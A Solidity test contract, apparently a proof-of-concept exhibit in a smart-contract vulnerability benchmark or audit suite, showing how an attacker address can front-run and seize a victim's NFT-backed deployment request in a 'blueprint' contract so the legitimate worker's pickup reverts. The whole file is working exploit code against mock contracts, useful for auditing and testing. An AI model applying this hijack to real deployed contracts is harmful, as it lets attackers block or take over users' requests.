// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_446_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes32 projA = keccak256("nft-proj-A");
        bytes32 projB = keccak256("nft-proj-B");
        bytes32 reqA = _createIssued(victim, projA, 1);
        bytes32 reqB = _createIssued(victim, projB, 2);

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projA, reqA)
        );
        assertTrue(okBefore, "legit worker pickup before failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projB, reqB);
        (, address pickedBy) = blueprint.requestDeploymentStatus(reqB);
        assertEq(pickedBy, attacker, "attacker did not pick up request");

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projB, reqB)
        );
        assertFalse(okAfter, "legit worker pickup after should revert");
    }

    function _createIssued(address victim, bytes32 proj, uint256 tokenId) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithNFT(proj, "base64Proposal", dummyAddress, "serverURL", tokenId);
    }
}
